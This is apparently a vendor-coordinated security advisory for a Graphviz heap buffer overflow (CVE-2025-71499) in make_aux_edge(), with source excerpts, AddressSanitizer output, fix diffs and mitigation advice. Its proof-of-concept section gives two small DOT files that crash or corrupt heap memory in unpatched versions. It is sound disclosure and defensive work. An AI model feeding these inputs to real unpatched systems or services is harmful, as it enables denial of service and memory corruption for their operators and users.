# Graphviz: Heap Buffer Overflow after Clamped Edge Length in `make_aux_edge()`

- **Advisory ID:** MCSAID-2025-035
- **CVE ID:** [CVE-2025-71499](https://www.cve.org/CVERecord?id=CVE-2025-71499)
- **Reported:** 2025-10-29
- **Published:** 2026-12-22
- **Severity:** High (CVSS 7.8 – CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H)
- **CVSS 4.0:** 8.5 (CVSS:4.0/AV:L/AC:L/AT:N/PR:N/UI:P/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N)
- **Vulnerability type:** Integer overflow leading to heap out-of-bounds read and write, denial of service and potential memory corruption
- **Current state:** Fix released by vendor in Graphviz 16.1.1
- **Exploitation:** Easy, not seen in the wild
- **Software:** [Graphviz](https://gitlab.com/graphviz/graphviz)
- **CWE:** [CWE-787: Out-of-bounds Write](https://cwe.mitre.org/data/definitions/787.html)
- **Discovered by:** Vlatko Kosturjak of Marlink Cyber

---

## Summary

Graphviz before 16.1.1 mishandles auxiliary edges whose required length does not fit into an `int`. When x coordinates are computed, `make_aux_edge()` (`lib/dotgen/position.c`) creates constraint edges whose minimum length is derived from node sizes. If the length exceeds `INT_MAX`, the function printed `Edge length ... larger than maximum 2147483647 allowed`, clamped the value to `INT_MAX` and carried on. Later calculations on these lengths overflow, the resulting coordinates are meaningless, and subsequent stages of the layout read and write outside heap allocations.

Crafted DOT files with huge `fontsize` or `height` values trigger the condition. Depending on the graph, the out-of-bounds access happens in the orthogonal edge router (`lib/ortho`) or in the spline code of `dot`. It crashes `dot` and applications that use `libgvc` and can corrupt heap memory.

---

## Affected Versions

| Version | Status |
|---------|--------|
| Graphviz < 16.1.1 | Vulnerable |
| git master at commit `730974fb9ac4` (tested) | Vulnerable |
| Graphviz 16.1.1 and later | Fixed |

The CVE record lists all Graphviz versions before 16.1.1 as affected. Four fuzzing reports with different crash locations share this root cause and are tracked under this single CVE.

---

## Impact

An attacker who can get a crafted DOT file processed by the `dot` layout engine can cause out-of-bounds heap reads and writes in later layout stages. The reproducers show a 4-byte write behind a heap array in the orthogonal router as well as out-of-bounds reads of 8 and 16 bytes. The practical consequences are a crash (denial of service) or heap memory corruption, with potential impact on integrity and confidentiality. Code execution has not been demonstrated.

---

## Exploitation

Exploitation requires that a victim, or an automated service, lays out an attacker-supplied graph with the `dot` layout engine (the default engine of the `dot` command). No special command-line options, privileges or configuration are needed. The smallest reproducer is 81 bytes long.

Typical exposure points are services and tools that render user-supplied DOT: documentation generators, wiki and issue-tracker plugins, CI pipelines, diagram-as-code tooling and any application that calls `gvLayout()`/`gvLayoutJobs()` from `libgvc` on untrusted input. We are not aware of exploitation in the wild.

---

## Details

### Root cause

`make_aux_edge()` stores the requested minimum length in an `int` field. Lengths above `INT_MAX` were reported but not treated as an error:

`lib/dotgen/position.c` ([Graphviz 16.1.0, lines 63–71](https://gitlab.com/graphviz/graphviz/-/blob/16.1.0/lib/dotgen/position.c#L63-L71)):

```c
static double
largeMinlen (double l)
{
  agerrorf(
        "Edge length %f larger than maximum %d allowed.\nCheck for overwide "
        "node(s).\n",
        l, INT_MAX);
  return INT_MAX;
}
```

`lib/dotgen/position.c` ([Graphviz 16.1.0, lines 183–199](https://gitlab.com/graphviz/graphviz/-/blob/16.1.0/lib/dotgen/position.c#L183-L199)):

```c
edge_t *make_aux_edge(node_t * u, node_t * v, double len, int wt)
{
    Agedgepair_t* e2 = gv_alloc(sizeof(Agedgepair_t));
    AGTYPE(&e2->in) = AGINEDGE;
    AGTYPE(&e2->out) = AGOUTEDGE;
    e2->out.base.data = gv_alloc(sizeof(Agedgeinfo_t));
    edge_t *const e = &e2->out;

    agtail(e) = u;
    aghead(e) = v;
    if (len > INT_MAX)
        len = largeMinlen (len);
    ED_minlen(e) = ROUND(len);
    ED_weight(e) = wt;
    fast_edge(e);
    return e;
}
```

The auxiliary graph built from these edges is then solved with network simplex. With edge lengths of `INT_MAX`, sums of lengths overflow `int`, and the x coordinates assigned to the nodes do not describe a valid layout. As the upstream fix puts it, continuing in this scenario simply leads to integer overflow in later calculations.

The code that consumes the coordinates assumes a consistent layout. In the first reproducer below, `splines=ortho` passes the node boxes to the orthogonal router, whose polygon partitioning writes behind a heap-allocated table in `make_new_monotone_poly()`. The other reports end in out-of-bounds reads in `get_angle()` and `freeMaze()` (orthogonal router) and in `swap_bezier()` (`dot` spline post-processing).

### Proof of Concept

The issue was found by fuzzing the `dot` layout engine. The minimized crashing input (`crash_32.dot`, reported in [#2772](https://gitlab.com/graphviz/graphviz/-/issues/2772)):

```dot
graph{{{0[0=0][0=0]}}[0=0]splines=ortho 0[0=0]00[0=0fontsize=900000000000000000]}
```

The exact bytes of the input can be recreated from the base64 encoding attached to the report:

```bash
base64 -d > crash_32.dot <<'EOF'
Z3JhcGh7e3swWzA9MF1bMD0wXX19WzA9MF1zcGxpbmVzPW9ydGhvIDBbMD0wXTAwWzA9MGZvbnRz
aXplPTkwMDAwMDAwMDAwMDAwMDAwMF19
EOF
```

Command used to reproduce (ASan build of `dot`):

```bash
ASAN_OPTIONS='abort_on_error=1:symbolize=1:detect_leaks=0' LSAN_OPTIONS='detect_leaks=0' /htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static -Kdot -Tdot /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_32.dot
```

### ASan output

The out-of-bounds write follows the error message about the overlong edge:

```
Warning: syntax ambiguity - badly delimited number '0f' in line 1 of /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_32.dot splits into two tokens
Error: Edge length 636396103067892864.000000 larger than maximum 2147483647 allowed.
Check for overwide node(s).
=================================================================
==2019217==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x5160000023a0 at pc 0x5ddf5dd2b9df bp 0x7fffd9d8fb10 sp 0x7fffd9d8fb00
WRITE of size 4 at 0x5160000023a0 thread T0
    #0 0x5ddf5dd2b9de in make_new_monotone_poly /htp/graphviz/graphviz-git/lib/ortho/partition.c:282
    #1 0x5ddf5dd2cc0c in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:488
    #2 0x5ddf5dd2c54b in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:373
    #3 0x5ddf5dd2efa6 in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:406
    #4 0x5ddf5dd2d604 in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:473
    #5 0x5ddf5dd2d882 in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:468
    #6 0x5ddf5dd2ea08 in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:573
    #7 0x5ddf5dd2df1a in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:514
    #8 0x5ddf5dd2da21 in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:498
    #9 0x5ddf5dd2dc99 in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:519
    #10 0x5ddf5dd2efa6 in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:406
    #11 0x5ddf5dd2d604 in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:473
    #12 0x5ddf5dd2d604 in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:473
    #13 0x5ddf5dd2d604 in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:473
    #14 0x5ddf5dd2efa6 in traverse_polygon /htp/graphviz/graphviz-git/lib/ortho/partition.c:406
    #15 0x5ddf5dd2fc4c in monotonate_trapezoids /htp/graphviz/graphviz-git/lib/ortho/partition.c:618
    #16 0x5ddf5dd307c0 in partition /htp/graphviz/graphviz-git/lib/ortho/partition.c:699
    #17 0x5ddf5dd27b5d in mkMaze /htp/graphviz/graphviz-git/lib/ortho/maze.c:488
    #18 0x5ddf5dcfe35e in orthoEdges /htp/graphviz/graphviz-git/lib/ortho/ortho.c:1228
    #19 0x5ddf5db0d555 in dot_splines_ /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:261
    #20 0x5ddf5db20e73 in dot_splines /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:485
    #21 0x5ddf5db00884 in dotLayout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:327
    #22 0x5ddf5db01896 in doDot /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:449
    #23 0x5ddf5db01896 in dot_layout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:513
    #24 0x5ddf5dc35408 in gvLayoutJobs /htp/graphviz/graphviz-git/lib/gvc/gvlayout.c:84
    #25 0x5ddf5dafe834 in main /htp/graphviz/graphviz-git/cmd/dot/dot.c:72
    #26 0x70768842a1c9 in __libc_start_call_main ../sysdeps/nptl/libc_start_call_main.h:58
    #27 0x70768842a28a in __libc_start_main_impl ../csu/libc-start.c:360
    #28 0x5ddf5dafe604 in _start (/htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static+0xca604) (BuildId: 5c82ba8b3599aa975efddde03f8b07d16c52fede)

0x5160000023a0 is located 0 bytes after 544-byte region [0x516000002180,0x5160000023a0)
allocated by thread T0 here:
    #0 0x7076892fd340 in calloc ../../../../src/libsanitizer/asan/asan_malloc_linux.cpp:77
    #1 0x5ddf5dd2f1f7 in gv_calloc ../../lib/util/alloc.h:36
    #2 0x5ddf5dd2f1f7 in monotonate_trapezoids /htp/graphviz/graphviz-git/lib/ortho/partition.c:587
    #3 0x5ddf5dd307c0 in partition /htp/graphviz/graphviz-git/lib/ortho/partition.c:699
    #4 0x5ddf5dd27b5d in mkMaze /htp/graphviz/graphviz-git/lib/ortho/maze.c:488
    #5 0x5ddf5dcfe35e in orthoEdges /htp/graphviz/graphviz-git/lib/ortho/ortho.c:1228
    #6 0x5ddf5db0d555 in dot_splines_ /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:261
    #7 0x5ddf5db20e73 in dot_splines /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:485
    #8 0x5ddf5db00884 in dotLayout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:327
    #9 0x5ddf5db01896 in doDot /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:449
    #10 0x5ddf5db01896 in dot_layout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:513
    #11 0x5ddf5dc35408 in gvLayoutJobs /htp/graphviz/graphviz-git/lib/gvc/gvlayout.c:84
    #12 0x5ddf5dafe834 in main /htp/graphviz/graphviz-git/cmd/dot/dot.c:72
    #13 0x70768842a1c9 in __libc_start_call_main ../sysdeps/nptl/libc_start_call_main.h:58
    #14 0x70768842a28a in __libc_start_main_impl ../csu/libc-start.c:360
    #15 0x5ddf5dafe604 in _start (/htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static+0xca604) (BuildId: 5c82ba8b3599aa975efddde03f8b07d16c52fede)

SUMMARY: AddressSanitizer: heap-buffer-overflow /htp/graphviz/graphviz-git/lib/ortho/partition.c:282 in make_new_monotone_poly
==2019217==ABORTING
```

### Additional reproducers

The following reports are tracked under the same CVE record and are resolved by the same fix:

| Issue | ASan summary (as reported) |
|-------|----------------------------|
| [#2772](https://gitlab.com/graphviz/graphviz/-/issues/2772) | `heap-buffer-overflow lib/ortho/partition.c:282 in make_new_monotone_poly` |
| [#2781](https://gitlab.com/graphviz/graphviz/-/issues/2781) | `heap-buffer-overflow lib/dotgen/dotsplines.c:145 in swap_bezier` |
| [#2771](https://gitlab.com/graphviz/graphviz/-/issues/2771) | `heap-buffer-overflow lib/ortho/maze.c:506 in freeMaze` |
| [#2777](https://gitlab.com/graphviz/graphviz/-/issues/2777) | `heap-buffer-overflow lib/ortho/partition.c:195 in get_angle` |

Input from [#2781](https://gitlab.com/graphviz/graphviz/-/issues/2781):

```dot
digraph{node[0=0height="1000000000000000000000000"0=0][]0->00[0=0]{rank=same;056;006}[00=0][0=""]graph[rankdir="LR"]056->006[label="0"][0=""]006->056[label="0"]0->6[]}
```

Build and test platform: Ubuntu 24.04.3, Graphviz git master (commit `730974fb9ac4`), `dot_static` built with `-fsanitize=address`. Line numbers in the sanitizer output refer to that commit and can differ from the release source excerpts shown above.

---

## Mitigations

The fix turns the overlong edge into a hard error: `make_aux_edge()` now frees the edge and returns NULL instead of clamping the length.

```diff
--- a/lib/dotgen/position.c
+++ b/lib/dotgen/position.c
@@ -64,16 +64,6 @@ dumpNS (graph_t * g)
 }
 #endif
 
-static double
-largeMinlen (double l)
-{
-  agerrorf(
-        "Edge length %f larger than maximum %d allowed.\nCheck for overwide "
-        "node(s).\n",
-        l, INT_MAX);
-  return INT_MAX;
-}
-
 /* When source and/or sink nodes are defined, it is possible that
  * after the auxiliary edges are added, the graph may still have 2 or
  * 3 components. To fix this, we put trivial constraints connecting the
@@ -199,8 +189,14 @@ edge_t *make_aux_edge(node_t * u, node_t * v, double len, int wt)
 
     agtail(e) = u;
     aghead(e) = v;
-    if (len > INT_MAX)
-	len = largeMinlen (len);
+    if (len > INT_MAX) {
+	agerrorf(
+	  "Edge length %f larger than maximum %d allowed.\nCheck for overwide "
+	  "node(s).\n", len, INT_MAX);
+	free(e2->out.base.data);
+	free(e2);
+	return NULL;
+    }
     ED_minlen(e) = ROUND(len);
     ED_weight(e) = wt;
     fast_edge(e);
```

A second commit makes `make_edge_pairs()` recognize that failure and stop the layout:

```diff
--- a/lib/dotgen/position.c
+++ b/lib/dotgen/position.c
@@ -359,8 +359,12 @@ static WUR int make_edge_pairs(graph_t *g) {
 		    m1 = -m0;
 		    m0 = 0;
 		}
-		make_aux_edge(sn, agtail(e), m0 + 1, ED_weight(e));
-		make_aux_edge(sn, aghead(e), m1 + 1, ED_weight(e));
+		if (make_aux_edge(sn, agtail(e), m0 + 1, ED_weight(e)) == NULL) {
+		    return -1;
+		}
+		if (make_aux_edge(sn, aghead(e), m1 + 1, ED_weight(e)) == NULL) {
+		    return -1;
+		}
 		ND_rank(sn) =
 		    MIN(ND_rank(agtail(e)) - m0 - 1,
 			ND_rank(aghead(e)) - m1 - 1);
```

The 16.1.1 changelog lists it as: "A crash when setting an excessively large minimum node height has been fixed. #2781".

- Upstream fix: [`f86899fcc071`](https://gitlab.com/graphviz/graphviz/-/commit/f86899fcc07151562135b9c65343c0cd8b50c902) – dotgen make_aux_edge: fail when an edge is too long
- Upstream fix: [`73c1fd4d19be`](https://gitlab.com/graphviz/graphviz/-/commit/73c1fd4d19bebb9d26fe02bdfcf5b131c7d41816) – dotgen make_edge_pairs: recognize and respond to 'make_aux_edge' failure
- Released in [Graphviz 16.1.1](https://gitlab.com/graphviz/graphviz/-/releases/16.1.1) (2026-11-08)

---

## Recommendations

- Upgrade to Graphviz 16.1.1 or later, or backport the upstream fix listed above.
- Consider validating numeric layout attributes such as `fontsize`, `width`, `height`, `nodesep` and `ranksep` against sane upper bounds before passing untrusted graphs to Graphviz.
- Do not run unpatched versions of `dot` (or applications embedding `libgvc`) on DOT files from untrusted sources.
- Where untrusted graphs must be rendered (web services, documentation and CI pipelines, wiki or chat integrations), run the layout in a separate, sandboxed and resource-limited process so that a crash or memory corruption cannot affect the calling application.

---

## Timeline

- 2025-10-29 – Vulnerability reported to the Graphviz maintainers (GitLab issues #2771, #2772, #2777, #2781)
- 2026-09-13 – Fixes committed upstream (`f86899fc`, `73c1fd4d`); issue #2781 closed
- 2026-11-02 – Issue #2777 closed
- 2026-11-08 – Graphviz 16.1.1 released with the fix
- 2026-11-12 – Issues #2771, #2772 closed
- 2026-12-17 – CVE-2025-71499 published (CNA: VulnCheck)
- 2026-12-22 – Public advisory released

---

## References

- GitLab issue: [#2771 – AddressSanitizer: heap-buffer-overflow lib/ortho/maze.c:506 in freeMaze](https://gitlab.com/graphviz/graphviz/-/issues/2771)
- GitLab issue: [#2772 – AddressSanitizer: heap-buffer-overflow lib/ortho/partition.c:282 in make_new_monotone_poly](https://gitlab.com/graphviz/graphviz/-/issues/2772)
- GitLab issue: [#2777 – AddressSanitizer: heap-buffer-overflow lib/ortho/partition.c:195 in get_angle](https://gitlab.com/graphviz/graphviz/-/issues/2777)
- GitLab issue: [#2781 – AddressSanitizer: heap-buffer-overflow lib/dotgen/dotsplines.c:145 in swap_bezier](https://gitlab.com/graphviz/graphviz/-/issues/2781)
- Upstream fix: [dotgen make_aux_edge: fail when an edge is too long](https://gitlab.com/graphviz/graphviz/-/commit/f86899fcc07151562135b9c65343c0cd8b50c902)
- Upstream fix: [dotgen make_edge_pairs: recognize and respond to 'make_aux_edge' failure](https://gitlab.com/graphviz/graphviz/-/commit/73c1fd4d19bebb9d26fe02bdfcf5b131c7d41816)
- Release: [Graphviz 16.1.1](https://gitlab.com/graphviz/graphviz/-/releases/16.1.1)
- CVE record: [CVE-2025-71499](https://www.cve.org/CVERecord?id=CVE-2025-71499)
- VulnCheck advisory: [Graphviz before 16.1.1 Heap-based Buffer Overflow via make_aux_edge](https://www.vulncheck.com/advisories/graphviz-before-16.1.1-heap-based-buffer-overflow-via-make-aux-edge)
- Marlink Cyber Security Advisory: [MCSAID-2025-035](https://github.com/marlinkcyber/advisories/blob/main/advisories/MCSAID-2025-035-graphviz-heap-buffer-overflow-make-aux-edge.md)
- Software: [Graphviz](https://gitlab.com/graphviz/graphviz)
